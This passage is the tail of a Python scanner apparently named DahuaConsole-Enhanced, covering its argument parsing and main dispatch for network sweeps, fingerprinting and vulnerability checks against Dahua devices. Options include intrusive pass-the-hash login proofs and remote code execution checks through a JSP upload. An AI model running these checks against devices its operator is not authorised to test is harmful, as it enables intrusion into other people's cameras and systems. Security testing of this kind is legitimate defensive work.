    parser = argparse.ArgumentParser(description=banner)
    parser.add_argument('--rhost', help='Remote target address (IP/FQDN)')
    parser.add_argument('--scan', help='Network scan: CIDR (192.168.1.0/24), '
                                      'range (10.0.0.1-10.0.0.254) or comma separated IPs')
    parser.add_argument('--fingerprint', action='store_true',
                        help='Only fingerprint the device (no vulnerability checks)')
    parser.add_argument('--vulnscan', action='store_true',
                        help='Run all vulnerability checks against --rhost')
    parser.add_argument('--auth', help='Credentials user:pass (enables authenticated checks)')
    parser.add_argument('--threads', type=int, default=32, help='Scan threads [default: 32]')
    parser.add_argument('--timeout', type=float, default=5.0, help='Socket timeout seconds')
    parser.add_argument('--force', action='store_true',
                        help='Enable intrusive verification (e.g. pass-the-hash login proof)')
    parser.add_argument('--rce', action='store_true',
                        help='Enable benign RCE verification for exploitable findings '
                             '(Smart Park JSP upload proof, EIMS command delay check)')
    parser.add_argument('--output', help='Save JSON report to file')
    args = parser.parse_args()

    print(banner)
    print('{}IMPORTANT: only use this tool on devices you own or are authorized to test.{}\n'.format(
        YELLOW, RESET))
    if args.rce:
        print('{}--rce: RCE verification will upload a harmless marker file (Smart Park) / '
              'run a localhost ping (EIMS) on vulnerable targets only.{}\n'.format(RED, RESET))

    if args.scan:
        scanner = NetScanner(args.scan, threads=args.threads, timeout=args.timeout)
        devices = scanner.scan()
        if args.vulnscan:
            all_findings = []
            for device in devices:
                vuln_scanner = VulnScanner(
                    device['host'], timeout=args.timeout, force=args.force, auth=args.auth,
                    rce=args.rce)
                fp, findings = vuln_scanner.run()
                Report.print_fingerprint(fp)
                Report.print_findings(findings, device['host'])
                all_findings.extend(findings)
            Report.print_summary(all_findings)
            if args.output:
                Report.save_json({
                    'tool': 'DahuaConsole-Enhanced/{}'.format(__version__),
                    'scan_date': datetime.now(timezone.utc).isoformat(),
                    'network': args.scan,
                    'devices': devices,
                    'findings': all_findings,
                    'summary': Report.summary(all_findings),
                }, args.output)
            return 0
        if args.output:
            Report.save_json({
                'tool': 'DahuaConsole-Enhanced/{}'.format(__version__),
                'scan_date': datetime.now(timezone.utc).isoformat(),
                'network': args.scan,
                'devices': devices,
            }, args.output)
        for device in devices:
            Report.print_fingerprint(device)
        return 0

    if not args.rhost:
        parser.parse_args(['-h'])

    if args.fingerprint:
        fp = DahuaFingerprint(args.rhost, args.timeout).collect()
        Report.print_fingerprint(fp)
        if args.output:
            Report.save_json(Report.to_json(args.rhost, fp, [], scan_only=True), args.output)
        return 0

    scanner = VulnScanner(args.rhost, timeout=args.timeout, force=args.force, auth=args.auth,
                          rce=args.rce)
    fp, findings = scanner.run()
    Report.print_fingerprint(fp)
    Report.print_findings(findings, args.rhost)
    Report.print_summary(findings)
    if args.output:
        Report.save_json(Report.to_json(args.rhost, fp, findings), args.output)
    return 0


if __name__ == '__main__':
    sys.exit(standalone_main())
